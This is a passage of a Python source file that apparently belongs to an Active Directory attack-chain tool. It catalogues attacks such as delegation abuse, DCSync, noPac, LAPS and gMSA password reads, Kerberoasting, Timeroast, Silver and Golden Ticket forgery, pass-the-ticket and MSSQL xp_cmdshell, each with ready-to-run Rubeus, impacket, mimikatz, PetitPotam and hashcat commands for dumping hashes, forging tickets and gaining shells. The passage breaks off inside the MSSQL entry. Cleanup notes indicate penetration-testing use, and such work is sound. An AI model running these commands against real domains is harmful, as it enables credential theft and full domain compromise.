             INSTALL['Rubeus'] + "\n"
             "Rubeus.exe s4u /user:{attacker} /rc4:<NT_HASH> /impersonateuser:Administrator "
             "/msdsspn:{target} /altservice:cifs,host,http,ldap /ptt"),
        ],
    },
    followup=[
        'Shell on the host the SPN points to (as Administrator).',
        'If the SPN targets a DC and you used -altservice ldap: DCSync is possible.',
        '-altservice lets you pivot from one service to another on the SAME host.',
    ],
    notes=[
        'Read-only abuse of an existing delegation — mutates NOTHING, so there is no cleanup.',
        'TrustedToAuthForDelegation=False means S4U2self returns a non-forwardable ST — use -force-forwardable or chain through RBCD.',
        'Protected Users / Sensitive (NOT_DELEGATED) accounts cannot be impersonated — pick a different target user.',
        'The impersonated user does NOT need to have logged in to the target — S4U2self generates a ticket from scratch.',
        'Clock skew > 5 min breaks Kerberos: sudo ntpdate {dc_ip} first.',
    ],
)

A('UnconstrainedDelegation',
    severity='CRITICAL', category='Delegation / Unconstrained',
    description='Target has TRUSTED_FOR_DELEGATION. Coerce a privileged account to auth -> capture their TGT.',
    where_to_find=[
        'BloodHound: node has "Unconstrained" badge.',
        'LDAP: userAccountControl & 0x80000.',
    ],
    inputs_needed={
        '-s': 'Local admin on the UC host.',
        '--extra': 'coerce-target=<DC_FQDN>',
    },
    target_format={'Computer': 'The UC host (where you capture TGTs)'},
    commands={
        'Computer': [
            ('rubeus-monitor', 'On UC host (Windows foothold + local admin): monitor LSASS for incoming TGTs',
             INSTALL['Rubeus'] + "\n"
             "C:\\Temp\\Rubeus.exe monitor /interval:5 /nowrap\n"
             "# Linux alt (no Windows needed): run krbrelayx.py on the UC host's inbound auth -\n"
             "" + INSTALL['krbrelayx'] + "\n"
             "# sudo python3 krbrelayx.py -u {attacker} -p '{password}' --krbsalt {domain} (see repo for UC capture mode)"),
            ('coerce-petitpotam', 'From Kali: coerce the DC to auth to the UC host',
             INSTALL['PetitPotam'] + "\n"
             "# <UC_HOST_FQDN> = the unconstrained host you control (listener); {dc_ip} = DC you coerce\n"
             "python3 PetitPotam.py -u {attacker} -p '{password}' -d {domain} <UC_HOST_FQDN> {dc_ip}\n"
             "# ALT coercions if PetitPotam is patched: PrinterBug / DFSCoerce / Coercer (see those attacks)"),
            ('ptt', 'Rubeus prints the DC01$ TGT -> inject it (Windows)',
             "C:\\Temp\\Rubeus.exe ptt /ticket:<base64_TGT>"),
            ('dcsync', 'As DC01$ -> DCSync',
             "impacket-secretsdump -k -no-pass {domain}/DC01\\$@<DC_FQDN> -just-dc"),
        ],
    },
    followup=['krbtgt hash -> Golden Ticket.'],
    notes=['DCs are always UC. Non-DC with UC = critical misconfig.',
           'Rubeus is a WINDOWS tool - you need a foothold + local admin on the UC host to run it. '
           'No AD state is mutated here (you only capture tickets), so there is nothing to clean up.',
           'Coercion needs your listener name resolvable - add a DNS record first if needed (see AddDnsRecord).'],
)


# -------------------- CATEGORY 3: DCSYNC ------------------------------

A('DCSync',
    severity='CRITICAL', category='Replication',
    description='Replication rights -> dump ALL hashes.',
    where_to_find=[
        'BloodHound: "DCSync" edge.',
        'LDAP: 2 ControlAccess ACEs on domain root (GUIDs 1131f6aa-* + 1131f6ad-*).',
    ],
    inputs_needed={'standard': 'Principal with replication rights.'},
    target_format={'Domain': 'Not needed (implicit) - but still pass -t with the domain DN '
                             '(e.g. DC=SUB,DC=POSEIDON,DC=YZX), NOT the dotted FQDN, so --target-type Domain is happy.'},
    examples=[
        "python3 adchain.py lookup DCSync -s jackie -t 'DC=SUB,DC=POSEIDON,DC=YZX' --target-type Domain -d SUB.POSEIDON.YZX --dc-ip 192.168.112.162 -p 'Pwned123!'",
    ],
    commands={
        'Domain': [
            ('dump-all', 'Dump everything',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc -outputfile /tmp/ntds"),
            ('dump-krbtgt', 'Just krbtgt (for Golden Ticket)',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc-user krbtgt"),
            ('dump-admin', 'Just Administrator',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc-user Administrator"),
            ('pth', 'FOLLOW-UP: PtH as Administrator',
             "# <ADMIN_NT_HASH> comes from the dump above: the line 'Administrator:500:<LM>:<NT>:::'\n"
             "#   secretsdump format is  user:RID:LMHASH:NTHASH:::  -> <ADMIN_NT_HASH> is the 4th field (the 32-hex NT).\n"
             "#   grep it out:  grep -i '^Administrator:' /tmp/ntds.ntds | cut -d: -f4\n"
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('golden', 'FOLLOW-UP: Golden Ticket (persistence)',
             "# <KRBTGT_HASH> = NT (4th field) of the 'krbtgt:502:<LM>:<NT>:::' line from the dump (or dump-krbtgt above):\n"
             "#   grep -i '^krbtgt:' /tmp/ntds.ntds | cut -d: -f4\n"
             "# <DOMAIN_SID> = the domain SID (ends before the user RID). Get it with:\n"
             "impacket-lookupsid '{domain}/{attacker}:{password}@{dc_ip}' 0 | grep -i 'Domain SID'\n"
             "impacket-ticketer -nthash '<KRBTGT_HASH>' -domain-sid '<DOMAIN_SID>' -domain {domain} Administrator\n"
             "# then use it:  export KRB5CCNAME=$(pwd)/Administrator.ccache ; impacket-wmiexec -k -no-pass {domain}/Administrator@{dc_fqdn}"),
            ('child-to-parent', 'FOLLOW-UP: child -> parent domain escalation (ExtraSIDs, #1 real-world trust path)',
             "# If {domain} is a CHILD domain (e.g. SUB.POSEIDON.YZX) of a parent (POSEIDON.YZX) via a\n"
             "# ParentChild trust with SID filtering NOT enforced, a DCSync of the CHILD escalates to the PARENT.\n"
             "# 1) From the -just-dc dump above, grab the inter-realm TRUST KEY (the <PARENT>$ / <CHILD>$ account hash).\n"
             "# 2) Get the CHILD domain SID and the PARENT domain SID:\n"
             "impacket-lookupsid '{domain}/{attacker}:{password}@{dc_ip}' 0 | grep -i 'Domain SID'\n"
             "#    parent: impacket-lookupsid '{domain}/{attacker}:{password}@<PARENT_DC_IP>' 0 | grep -i 'Domain SID'\n"
             "# 3) Forge a Golden Ticket with Enterprise Admins (-519) of the PARENT as ExtraSID:\n"
             "impacket-ticketer -nthash '<KRBTGT_HASH>' -domain-sid '<CHILD_SID>' -domain {domain} "
             "-extra-sid '<PARENT_SID>-519' Administrator\n"
             "# 4) Use it to DCSync the PARENT (now Enterprise Admin across the forest):\n"
             "export KRB5CCNAME=Administrator.ccache\n"
             "impacket-secretsdump -k -no-pass '<PARENT_DOMAIN>/Administrator@<PARENT_DC_FQDN>' -just-dc"),
            ('mimikatz', 'ALT: Mimikatz on Windows (foothold required)',
             INSTALL['mimikatz'] + "\n"
             "mimikatz.exe \"lsadump::dcsync /domain:{domain} /user:krbtgt\" exit"),
            ('nxc', 'ALT: nxc --ntds (dumps NTDS when you are DA / have the rights, default Kali)',
             "nxc smb {dc_ip} -u {attacker} -p '{password}' --ntds"),
        ],
    },
    followup=['Output: NTLM, Kerberos keys (AES), cleartext (gMSA/legacy).'],
    notes=['Read-only replication - DCSync itself mutates nothing, so no cleanup (it is loud in DC logs though).',
           '--use-vss is slower; DRSUAPI is default and fastest.'],
)

A('noPac',
    severity='CRITICAL', category='Replication',
    description='CVE-2021-42278 + 42287 (sAMAccountName spoofing). ANY domain user who can create a '
                'computer (MAQ>0) renames it to a DC name to get a DC-equivalent TGS -> impersonate the '
                'DC -> DCSync. No special ACL needed - just a valid low-priv account.',
    where_to_find=['Unpatched DC (pre Nov-2021). nxc smb <DC> -u <u> -p <p> -M nopac  -> VULNERABLE.',
                   'Prereq: ms-DS-MachineAccountQuota > 0 (default 10).'],
    inputs_needed={'standard': 'Any valid domain user + MAQ>0.'},
    target_format={'any': 'Not needed - targets the DC itself.'},
    commands={
        'any': [
            ('detect', 'Check if the DC is vulnerable (detection only)',
             "nxc smb {dc_ip} -u {attacker} -p '{password}' -M nopac"),
            ('check-maq', 'Prereq: confirm MachineAccountQuota > 0 (you must be able to add a computer)',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' -M maq"),
            ('exploit', 'Run noPac: get a DA shell / dump',
             INSTALL['noPac'] + "\n"
             "# <DC_HOSTNAME> = DC short name (e.g. DC01) - get it from: nxc smb {dc_ip} (name:...) banner.\n"
             "# DC FQDN must be in /etc/hosts + clock within 5 min (see nxc-ref SETUP).\n"
             "python3 noPac.py {domain}/{attacker}:'{password}' -dc-ip {dc_ip} -dc-host <DC_HOSTNAME> "
             "--impersonate Administrator -use-ldap -dump -just-dc-user {domain}/krbtgt"),
            ('shell', 'Or get a SYSTEM shell on the DC',
             "python3 noPac.py {domain}/{attacker}:'{password}' -dc-ip {dc_ip} -dc-host <DC_HOSTNAME> "
             "--impersonate Administrator -use-ldap -shell"),
            ('impacket-alt', 'ALT: impacket sam_the_admin style (if noPac.py unavailable, default Kali)',
             "impacket-getST -spn 'cifs/<DC_HOSTNAME>.{domain}' -impersonate Administrator "
             "-dc-ip {dc_ip} '{domain}/{attacker}:{password}'"),
            ('cleanup', 'CLEANUP: delete the spoofed computer account noPac created',
             "# noPac adds a computer (default name randomised) and renames its sAMAccountName to the DC's.\n"
             "# List recently-created computers and delete yours:\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(objectClass=computer)' --attributes sAMAccountName,whenCreated\n"
             "impacket-addcomputer '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -computer-name '<SPOOFED$>' -delete"),
        ],
    },
    followup=['DC-equivalent TGS -> secretsdump -k -> full domain. See DCSync for post-dump steps.'],
    notes=['Needs DC FQDN in /etc/hosts + time sync (see nxc-ref SETUP). <DC_HOSTNAME> is the short name (e.g. DC01).',
           'Prereq: ms-DS-MachineAccountQuota > 0 (default 10) - noPac must create a computer account.',
           'Patched by KB5008380/KB5008602 (Nov 2021). Still common on un-patched lab DCs.',
           'CLEANUP: delete the machine account noPac created (last Option) - document the spoofed name.'],
)


# -------------------- CATEGORY 4: LAPS / gMSA -------------------------

A('ReadLAPSPassword',
    severity='HIGH', category='LAPS',
    description='Read local Administrator pw managed by LAPS.',
    where_to_find=[
        'BloodHound: "ReadLAPSPassword" edge to a Computer node (you hold the AllExtendedRights/ReadProperty).',
        'Target computer sAMAccountName: BloodHound node -> Properties -> samaccountname (ends in $).',
        'Which computers have LAPS: nxc ldap {dc_ip} -u <you> -p <pass> -M laps (lists readable ones).',
    ],
    inputs_needed={
        '-t': 'Computer sAMAccountName. BloodHound: node -> Properties -> samaccountname.',
        '--target-type': 'Computer.',
    },
    target_format={'Computer': COMPUTER_TARGET_FORMAT},
    commands={
        'Computer': [
            ('nxc', 'Dump LAPS pw (both v1 + v2 attribute names)',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName={t_sam})' 'ms-Mcs-AdmPwd,msLAPS-Password,msLAPS-EncryptedPassword'"),
            ('bloodyAD', 'ALT: bloodyAD',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} get object '{t_sam}' --attr ms-Mcs-AdmPwd,msLAPS-Password,msLAPS-EncryptedPassword"),
            ('decrypt-v2', 'If msLAPS-EncryptedPassword, decrypt (requires decryption principal)',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' -M laps"),
            ('use-laps', 'Login as local Admin',
             "evil-winrm -i {target_fqdn} -u Administrator -p '<LAPS_PASSWORD>'"),
        ],
    },
    followup=['Local admin -> dump SAM/LSA, cached creds.'],
    notes=['Read-only attack - mutates NOTHING, so no cleanup.',
           'v1: ms-Mcs-AdmPwd (plaintext). v2: msLAPS-EncryptedPassword (DPAPI-NG, needs a decryption principal).'],
)

A('ReadGMSAPassword',
    severity='HIGH', category='gMSA',
    description='Read gMSA auto-rotating password.',
    where_to_find=[
        'BloodHound: "ReadGMSAPassword" edge to a gMSA (the "msDS-GroupManagedServiceAccount" node type).',
        'LDAP: gMSAs have msDS-ManagedPassword readable only by principals in msDS-GroupMSAMembership.',
        'Find gMSAs: nxc ldap {dc_ip} -u <you> -p <pass> --query "(objectClass=msDS-GroupManagedServiceAccount)" --attributes sAMAccountName.',
    ],
    inputs_needed={'-t': 'gMSA sAMAccountName (ends in $). BloodHound node -> Properties -> samaccountname.'},
    target_format={'User': 'sAMAccountName$'},
    commands={
        'User': [
            ('gMSADumper', 'Dump the managed password (-> NT hash)',
             INSTALL['gMSADumper'] + "\n"
             "python3 gMSADumper.py -u {attacker} -p '{password}' -d {domain} --dc {dc_ip}\n"
             "# prints the gMSA NT hash (and AES keys) - no cracking needed"),
            ('nxc', 'ALT: nxc gmsa module (default Kali)',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --gmsa"),
            ('bloodyAD', 'ALT: bloodyAD get managed password (default Kali)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} get object '{t_sam}' --attr msDS-ManagedPassword"),
            ('getTGT', 'Use NT hash for TGT',
             "impacket-getTGT '{domain}/{t_sam}' -hashes ':<GMSA_NT_HASH>' -dc-ip {dc_ip}"),
            ('shell', 'Shell as gMSA',
             "export KRB5CCNAME={t_sam}.ccache\nimpacket-wmiexec -k -no-pass '{domain}/{t_sam}@<target>'"),
        ],
    },
    followup=['Check gMSA group memberships.'],
    notes=['Read-only attack - mutates NOTHING, so no cleanup required.',
           'Password rotates every 30 days (managed by AD); the dumped hash is valid until the next rotation.'],
)


# -------------------- CATEGORY 5: KERBEROS ----------------------------

A('Kerberoast',
    severity='HIGH', category='Kerberos',
    description='Request TGS for SPN accounts -> offline crack.',
    where_to_find=['LDAP: users with servicePrincipalName != null.'],
    inputs_needed={'standard': 'Any domain user.'},
    target_format={'User': 'Not needed - roasts all SPN users.'},
    commands={
        'any': [
            ('enum', 'List SPN users',
             "impacket-GetUserSPNs '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
            ('roast-all', 'Roast all',
             "impacket-GetUserSPNs '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -request -outputfile /tmp/kerb.txt"),
            ('roast-one', 'Target one',
             "impacket-GetUserSPNs '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -request-user <USER> -outputfile /tmp/kerb.txt"),
            ('crack-rc4', 'Crack RC4 (default)',
             "hashcat -m 13100 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt --force --status"),
            ('crack-aes', 'Crack AES256 (if forced)',
             "hashcat -m 19700 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt --force"),
            ('rubeus', 'ALT: Windows foothold - standard kerberoast',
             INSTALL['Rubeus'] + "\n"
             "Rubeus.exe kerberoast /format:hashcat /outfile:C:\\Temp\\kerb.txt /nowrap"),
            ('rubeus-tgtdeleg', 'ALT: Force RC4 via /tgtdeleg (easier crack when AES-only accounts exist)',
             "Rubeus.exe kerberoast /tgtdeleg /format:hashcat /outfile:C:\\Temp\\kerb.txt /nowrap"),
            ('rubeus-stealth', 'ALT: Stealth mode - only vulnerable accounts (noPreAuth / RC4 only)',
             "Rubeus.exe kerberoast /nopreauth:ANONYMOUS /format:hashcat /nowrap"),
        ],
    },
    followup=[
        'You cracked a service account password. USE IT:',
        "  nxc smb <SUBNET>/24 -u <SVC_USER> -p '<CRACKED_PW>'    # spray -> look for (Pwn3d!)",
        "  evil-winrm -i <HOST> -u <SVC_USER> -p '<CRACKED_PW>'   # shell on a (Pwn3d!) host",
        "  impacket-wmiexec '{domain}/<SVC_USER>:<CRACKED_PW>'@<HOST>",
        'If the svc account is DA / in a privileged group:',
        "  impacket-secretsdump '{domain}/<SVC_USER>:<CRACKED_PW>@{dc_ip}' -just-dc",
        'Mark it Owned in BloodHound and re-run adchain for its outbound edges.',
    ],
    notes=['Read-only (requests TGS for accounts that ALREADY have an SPN) - mutates nothing, no cleanup. '
           'If you had to WRITE an SPN to force it, that is WriteSPN/targeted Kerberoast - remove the SPN there.',
           '2019+/2025 DCs often issue AES tickets (etype 17/18) -> crack with -m 19600 (AES128) / -m 19700 (AES256), not 13100.',
           'To force the easier-to-crack RC4 (etype 23 -> -m 13100): use Rubeus /tgtdeleg from a Windows foothold. '
           'impacket-GetUserSPNs has no RC4-force flag; it requests whatever etype the account supports.'],
)

A('ASREPRoast',
    severity='HIGH', category='Kerberos',
    description='Users with DONT_REQ_PREAUTH -> AS-REP without creds.',
    where_to_find=['LDAP: userAccountControl & 0x400000.'],
    inputs_needed={'optional': 'Attacker creds optional (user list needed for anonymous).'},
    target_format={'User': 'sAMAccountName'},
    commands={
        'any': [
            ('enum-with-creds', 'Find vulnerable users (authenticated)',
             "impacket-GetNPUsers '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -request -format hashcat -outputfile /tmp/asrep.txt"),
            ('anonymous', 'ALT: anonymous with user list (requires -request flag with -no-pass in impacket 0.11+)',
             "impacket-GetNPUsers '{domain}/' -usersfile users.txt -no-pass -request -dc-ip {dc_ip} -format hashcat -outputfile /tmp/asrep.txt"),
            ('rubeus', 'ALT: Windows foothold',
             INSTALL['Rubeus'] + "\n"
             "Rubeus.exe asreproast /format:hashcat /outfile:C:\\Temp\\asrep.txt /nowrap"),
            ('crack', 'Crack',
             "hashcat -m 18200 /tmp/asrep.txt /usr/share/wordlists/rockyou.txt --force"),
        ],
    },
    followup=[
        'You cracked the user password. USE IT:',
        "  nxc smb <SUBNET>/24 -u <USER> -p '<CRACKED_PW>'    # spray -> look for (Pwn3d!)",
        "  evil-winrm -i <HOST> -u <USER> -p '<CRACKED_PW>'   # shell on a (Pwn3d!) host",
        'Mark the user Owned in BloodHound and re-run adchain for its outbound edges.',
    ],
    notes=['Read-only (requests AS-REP for accounts that ALREADY have DONT_REQ_PREAUTH) - mutates nothing, no cleanup. '
           'If you had to SET the flag yourself, that is WriteAccountRestrictions - revert the flag there.',
           'nxc alt (default Kali): nxc ldap {dc_ip} -u {attacker} -p \'{password}\' --asreproast /tmp/asrep.hash'],
)

A('Timeroast',
    severity='HIGH', category='Kerberos / NTP',
    description='Request signed NTP timestamps -> extract computer account hash offline, no auth.',
    where_to_find=['DC NTP (UDP 123) signs with RID. All DCs.'],
    inputs_needed={'--dc-ip': 'DC acting as NTP server.'},
    target_format={'Computer': 'Not needed - sprays RIDs 1000-10000.'},
    commands={
        'any': [
            ('timeroast', 'Capture signed NTP responses (no auth needed)',
             INSTALL['timeroast'] + "\n"
             "# {dc_ip} = any DC (it is the NTP server). No creds required.\n"
             "python3 timeroast.py {dc_ip} -o /tmp/tr.txt"),
            ('nxc', 'ALT: nxc timeroast module (default Kali, needs creds)',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' -M timeroast"),
            ('crack', 'Crack (hashcat -m 31300)',
             "hashcat -m 31300 /tmp/tr.txt /usr/share/wordlists/rockyou.txt --force"),
        ],
    },
    followup=[
        'You cracked a COMPUTER account hash. Bridge to Kerberos:',
        "  impacket-getTGT '{domain}/<COMPUTER>$' -hashes :<CRACKED_NT> -dc-ip {dc_ip}",
        "  export KRB5CCNAME=<COMPUTER>.ccache",
        'Then: Shadow Credentials (certipy-ad shadow auto) or RBCD (impacket-rbcd) on that computer.',
        'If the computer IS a DC: DCSync directly with the machine hash.',
    ],
    notes=['SpecterOps 2024. Not patched. Read-only (no mutation) - nothing to clean up.',
           'Computer passwords rotate every 30 days and are random - a crack succeeds only on weak/legacy machine pws.'],
)

A('SilverTicket',
    severity='CRITICAL', category='Kerberos / Persistence',
    description='Forge TGS for a service using the service account hash. Offline, no DC traffic.',
    where_to_find=[
        'PREREQ: NT hash (or AES key) of the SERVICE account - a machine account (ends in $) or a user with an SPN.',
        'Machine hash: dump via secretsdump/Timeroast; user-SPN hash: Kerberoast + crack.',
        'Domain SID: impacket-lookupsid, or nxc ldap {dc_ip} ... --query "(objectClass=domain)" --attributes objectSid.',
    ],
    inputs_needed={'--extra': 'service=cifs|host|http  spn-host=target.fqdn  service-hash=<NT>  domain-sid=<SID>'},
    target_format={'Computer': 'The service SPN target.'},
    commands={
        'any': [
            ('get-sid', 'STEP 1: Get the domain SID (needed for the forge)',
             "impacket-lookupsid '{domain}/{attacker}:{password}@{dc_ip}' 0 | grep -i 'Domain SID'   # -> <DOMAIN_SID>"),
            ('forge-cifs', 'STEP 2a: Forge Silver Ticket for CIFS (SMB access = file shares, psexec)',
             "# <SERVICE_NT_HASH> = NT hash of the target machine account (e.g. DC01$) or service account\n"
             "# <HOST_FQDN> = target hostname (e.g. DC01.sern.local)\n"
             "impacket-ticketer -nthash '<SERVICE_NT_HASH>' -domain-sid '<DOMAIN_SID>' -domain {domain} \\\n"
             "    -spn cifs/<HOST_FQDN> Administrator"),
            ('forge-host', 'STEP 2b: Forge for HOST service (WinRM, scheduled tasks, WMI)',
             "impacket-ticketer -nthash '<SERVICE_NT_HASH>' -domain-sid '<DOMAIN_SID>' -domain {domain} \\\n"
             "    -spn host/<HOST_FQDN> Administrator"),
            ('forge-http', 'STEP 2c: Forge for HTTP (WinRM/HTTPS, ADWS)',
             "impacket-ticketer -nthash '<SERVICE_NT_HASH>' -domain-sid '<DOMAIN_SID>' -domain {domain} \\\n"
             "    -spn http/<HOST_FQDN> Administrator"),
            ('forge-ldap', 'STEP 2d: Forge for LDAP (DCSync-like on a DC)',
             "impacket-ticketer -nthash '<SERVICE_NT_HASH>' -domain-sid '<DOMAIN_SID>' -domain {domain} \\\n"
             "    -spn ldap/<HOST_FQDN> Administrator"),
            ('forge-aes', 'ALT: Forge with AES key (stealthier, avoids RC4 downgrade detection)',
             "impacket-ticketer -aesKey '<SERVICE_AES256_KEY>' -domain-sid '<DOMAIN_SID>' -domain {domain} \\\n"
             "    -spn cifs/<HOST_FQDN> Administrator"),
            ('use-cifs', 'STEP 3a: Use CIFS ticket -> SMB shell',
             "export KRB5CCNAME=Administrator.ccache\n"
             "impacket-psexec -k -no-pass {domain}/Administrator@<HOST_FQDN>\n"
             "impacket-smbclient -k -no-pass {domain}/Administrator@<HOST_FQDN>"),
            ('use-wmiexec', 'STEP 3b: Use HOST/HTTP ticket -> WMI/WinRM shell',
             "export KRB5CCNAME=Administrator.ccache\n"
             "impacket-wmiexec -k -no-pass {domain}/Administrator@<HOST_FQDN>"),
            ('use-dcsync', 'STEP 3c: Use LDAP ticket on a DC -> DCSync',
             "export KRB5CCNAME=Administrator.ccache\n"
             "impacket-secretsdump -k -no-pass {domain}/Administrator@<HOST_FQDN> -just-dc"),
            ('mimikatz', 'ALT: Windows foothold (mimikatz)',
             INSTALL['mimikatz'] + "\n"
             "mimikatz.exe \"kerberos::golden /user:Administrator /domain:{domain} /sid:<DOMAIN_SID> "
             "/target:<HOST_FQDN> /service:cifs /rc4:<SERVICE_NT_HASH> /ptt\" exit"),
        ],
    },
    followup=['Admin on the SPECIFIC host the SPN targets (NOT domain-wide like Golden Ticket).',
              'For SMB (cifs) -> file access + psexec. For LDAP on DC -> DCSync equivalent.',
              'Each service needs its own Silver Ticket (cifs ≠ host ≠ ldap).'],
    notes=['PREREQ: you must ALREADY hold the service account NT hash (or AES key). '
           'Get it from: secretsdump of the target host, Kerberoast+crack of a service user, or Timeroast.',
           'Offline forgery (no DC write) - nothing to clean up, but document the forged ticket.',
           'Silver = one service on one host (unlike Golden which is domain-wide). '
           'Changing the service account password invalidates the Silver Ticket.',
           'PAC validation (since KB5008380) may catch Silver Tickets on patched DCs — if auth fails, '
           'try Golden Ticket with the krbtgt hash instead.'],
)

A('GoldenTicket',
    severity='CRITICAL', category='Kerberos / Persistence',
    description='Forge TGT with krbtgt hash. Any user to any service.',
    where_to_find=[
        'PREREQ: krbtgt NT hash (or AES key) - you only get this AFTER a full compromise (DCSync / NTDS dump).',
        'krbtgt hash: impacket-secretsdump ... -just-dc-user krbtgt (see DCSync attack).',
        'Domain SID: impacket-lookupsid, or nxc ldap {dc_ip} -u <u> -p <p> --query "(objectClass=domain)" --attributes objectSid.',
    ],
    inputs_needed={'--extra': 'krbtgt-hash=<NT>  domain-sid=<SID>  (both obtained from a prior DCSync)'},
    target_format={'Domain': 'Not needed.'},
    commands={
        'any': [
            ('get-sid', 'Get Domain SID',
             "impacket-lookupsid '{domain}/{attacker}:{password}@{dc_ip}' 0 | head -5"),
            ('forge', 'Forge Golden (impacket, default Kali)',
             "impacket-ticketer -nthash '<KRBTGT_NT_HASH>' -domain-sid '<DOMAIN_SID>' -domain {domain} Administrator"),
            ('forge-mimikatz', 'ALT: Windows foothold (mimikatz golden ticket)',
             INSTALL['mimikatz'] + "\n"
             "mimikatz.exe \"kerberos::golden /user:Administrator /domain:{domain} /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NT_HASH> /ptt\" exit"),
            ('dcsync-with-it', 'Use for DCSync',
             "export KRB5CCNAME=Administrator.ccache\nimpacket-secretsdump -k -no-pass {domain}/Administrator@<DC_FQDN>"),
        ],
    },
    followup=['Persistence until krbtgt reset twice.'],
    notes=['PREREQ: you must ALREADY hold the krbtgt hash (post-DCSync) - this is a persistence/forgery step, not an escalation.',
           'The forged ticket is offline (no DC write) so there is no AD object to clean up, but DOCUMENT that a Golden '
           'Ticket was minted - full remediation requires resetting krbtgt TWICE.'],
)

A('PassTheTicket',
    severity='HIGH', category='Kerberos',
    description='You found/stole a Kerberos ticket on disk or in memory (.ccache on Linux, '
                '.kirbi on Windows) - load it and act as that principal. No password/hash needed.',
    where_to_find=['Looted .kirbi / .ccache (e.g. attacker dumped a DA ticket to disk).',
                   'Dumped from memory: mimikatz sekurlsa::tickets /export, or Rubeus dump.',
                   'A .ccache produced by certipy-ad shadow auto / impacket-getTGT.'],
    inputs_needed={'--extra': 'ticket=<path to .ccache or .kirbi>'},
    target_format={'any': 'The principal the ticket belongs to (often Administrator)'},
    commands={
        'any': [
            ('linux-ccache', 'Linux: load a .ccache and use it',
             "export KRB5CCNAME=$(pwd)/<TICKET>.ccache\n"
             "klist                                   # confirm it's loaded + not expired\n"
             "nxc smb <HOST> -u {t_sam} -k --use-kcache\n"
             "impacket-wmiexec -k -no-pass {domain}/{t_sam}@<HOST>"),
            ('convert-kirbi', 'Convert a Windows .kirbi -> .ccache for Linux tools',
             "impacket-ticketConverter <TICKET>.kirbi <TICKET>.ccache\n"
             "export KRB5CCNAME=$(pwd)/<TICKET>.ccache"),
            ('windows-ptt', 'Windows foothold: inject the ticket into your session',
             INSTALL['mimikatz'] + "\n"
             + INSTALL['Rubeus'] + "\n"
             "# mimikatz:\n"
             "kerberos::ptt <TICKET>.kirbi\n"
             "klist\n"
             "# OR Rubeus:\n"
             "Rubeus.exe ptt /ticket:<TICKET>.kirbi"),
            ('dcsync-with-it', 'If it is a DA ticket -> DCSync straight away',
             "impacket-secretsdump -k -no-pass {domain}/{t_sam}@<DC_FQDN> -just-dc"),
        ],
    },
    followup=['Fix clock skew first if auth fails: sudo ntpdate <DC_IP> (or sudo rdate -n <DC_IP>).'],
    notes=['Kerberos needs DC FQDN resolvable + time within 5 min of the DC (see nxc-ref SETUP).',
           '.kirbi = Windows (mimikatz/Rubeus) format; .ccache = Linux (impacket) format; convert with ticketConverter.'],
)

A('OverpassTheHash',
    severity='HIGH', category='Kerberos',
    description='Pass-the-Key / OverPtH: you have an NT hash (or AES key) but want a Kerberos TGT '
                '(to use -k tools, or because NTLM is blocked). Turn the hash into a TGT.',
    where_to_find=['You hold an NT hash and want Kerberos instead of NTLM (PtH blocked / SMB signing).',
                   'Any attack above that yielded a hash.'],
    inputs_needed={'-H': 'The NT hash of the principal.'},
    target_format={'any': 'The principal whose hash you hold'},
    commands={
        'any': [
            ('hash-to-tgt', 'NT hash -> TGT (ccache)',
             "impacket-getTGT '{domain}/{t_sam}' -hashes :<NT_HASH> -dc-ip {dc_ip}\n"
             "export KRB5CCNAME=$(pwd)/{t_sam}.ccache"),
            ('aes-to-tgt', 'ALT: AES key -> TGT (stealthier, avoids RC4)',
             "impacket-getTGT '{domain}/{t_sam}' -aesKey <AES256_KEY> -dc-ip {dc_ip}"),
            ('use', 'Use the TGT on any protocol (no password/hash on the wire)',
             "nxc smb <HOST> -u {t_sam} -k --use-kcache\n"
             "impacket-wmiexec -k -no-pass {domain}/{t_sam}@<HOST>"),
            ('windows', 'Windows foothold: Rubeus overpass-the-hash',
             INSTALL['Rubeus'] + "\n"
             "Rubeus.exe asktgt /user:{t_sam} /rc4:<NT_HASH> /ptt"),
        ],
    },
    followup=['Now behaves like Pass-the-Ticket - see PassTheTicket for what to do with the ccache.'],
    notes=['Needs DC FQDN resolvable + time sync (see nxc-ref SETUP). This is the bridge from a hash to Kerberos.'],
)

A('MSSQL',
    severity='HIGH', category='Lateral / SQLAdmin',
    description='BloodHound "SQLAdmin" edge or a reachable MSSQL where your user is sysadmin OR '
                'can impersonate one. Login -> impersonate sa -> xp_cmdshell -> SYSTEM/shell. '
                'Also: coerce the SQL service account auth for relay/crack.',
    where_to_find=['BloodHound: "SQLAdmin" edge from your user to a computer.',
                   'nxc mssql <HOST> -u <u> -p <p>  -> (Pwn3d!) means you are already sysadmin.',
                   'Open 1433 you can only reach after a pivot (chisel/ssh -L).'],
    inputs_needed={'--extra': 'mssql_host=<HOST>'},
    target_format={'Computer': 'The MSSQL host'},
    commands={
        'Computer': [
            ('connect', 'Authenticate to MSSQL',
             "impacket-mssqlclient '{domain}/{attacker}:{password}'@{t_sam} -windows-auth"),
            ('enum-impersonate', 'Who can you impersonate? (SQL command, inside mssqlclient)',
             "enum_impersonate\n"
             "# OR via nxc:  nxc mssql {t_sam} -u {attacker} -p '{password}' -M mssql_priv"),
            ('become-sa', 'Impersonate sa (inside mssqlclient)',
             "exec_as_login sa\n"
             "SELECT SYSTEM_USER;        -- confirm you are now sa"),
            ('xpcmd', 'Enable + use xp_cmdshell for command exec (inside mssqlclient)',
             "enable_xp_cmdshell\n"
             "xp_cmdshell whoami\n"
